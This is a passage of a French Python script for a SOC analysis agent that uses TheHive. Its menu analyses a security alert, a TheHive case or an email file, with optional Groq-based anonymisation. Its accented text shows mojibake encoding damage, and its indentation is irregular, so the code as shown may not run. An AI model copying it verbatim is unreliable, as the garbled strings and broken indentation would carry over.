Recommandation: Isolation immÃ©diate de LAPTOP-FIN-078
"""

   
    # Nouveau : demander Ã  l'utilisateur de choisir le mode
     print("=== Agent SOC avec intÃ©gration TheHive ===")
     mode = input("\nChoisissez le mode:\n1. Analyser une alerte\n2. Analyser un cas TheHive\n3. Analyser un email\nVotre choix (1, 2 ou 3): ")
    
     agent = create_agent()

         
     global ANONYMIZER
     
     # RÃ©initialiser l'anonymizer selon le choix de l'utilisateur
     if mode == "1":
         use_anon = input("\nðŸ”’ Activer l'anonymisation des donnÃ©es ? (o/n) [dÃ©faut: o]: ").lower()
         if use_anon == 'n':
             ANONYMIZER = None
             print("âŒ Anonymisation dÃ©sactivÃ©e pour cette session")
         elif ANONYMIZER:
             print(f"âœ… Anonymisation activÃ©e avec Groq")
         else:
             # Essayer de crÃ©er l'anonymizer si pas dÃ©jÃ  fait
             try:
                 ANONYMIZER = GroqAnonymizer(
                     api_key=os.getenv("GROQ_API_KEY", ""),
                     enable_tracking=True
                 )
                 print("âœ… Anonymisation activÃ©e")
             except:
                 print("âš ï¸ Anonymisation non disponible")
    
     if mode == "1":
    # Mode existant : analyser une alerte

        print("\nAnalyse de l'alerte en cours...")
    
        alert_type_json = classify_security_alert(alert_text)
        alert_type = json.loads(alert_type_json)['type']
        print(f"Type d'alerte dÃ©tectÃ©: {alert_type}")
    
        out = investigate_alert(alert_text, agent, alert_type=alert_type)
        print(out)
        
     elif mode == "2":
         # Nouveau mode : analyser un cas TheHive
         case_id = input("Entrez l'ID du cas TheHive (ex: ~53320): ")
         
         print(f"\nAnalyse du cas {case_id} en cours...")
         result = analyze_thehive_case(case_id, agent)
         print(result)
    
     elif mode == "3":
        # Mode 3 : Analyse complÃ¨te d'email avec agent SOC
        email_path = input("Entrez le chemin vers le fichier email (.eml): ")
        
        # VÃ©rifier que le fichier existe
        import os
        if not os.path.exists(email_path):
            print(f"âŒ Erreur: Le fichier {email_path} n'existe pas.")
            return
        
        print(f"\nAnalyse de l'email {email_path} en cours...")
        print("ðŸ“§ Extraction des IOCs...")
        print("ðŸ” Enrichissement via VirusTotal, AbuseIPDB, Shodan...")
        print("ðŸ¤– GÃ©nÃ©ration du rapport SOC...\n")
        
        # Utilise analyze_email_alert qui fait l'analyse complÃ¨te
        result = analyze_email_alert(email_path, agent)
        print(result)
        
     else:
         print("âŒ Choix invalide.")

if __name__ == "__main__":
   main()

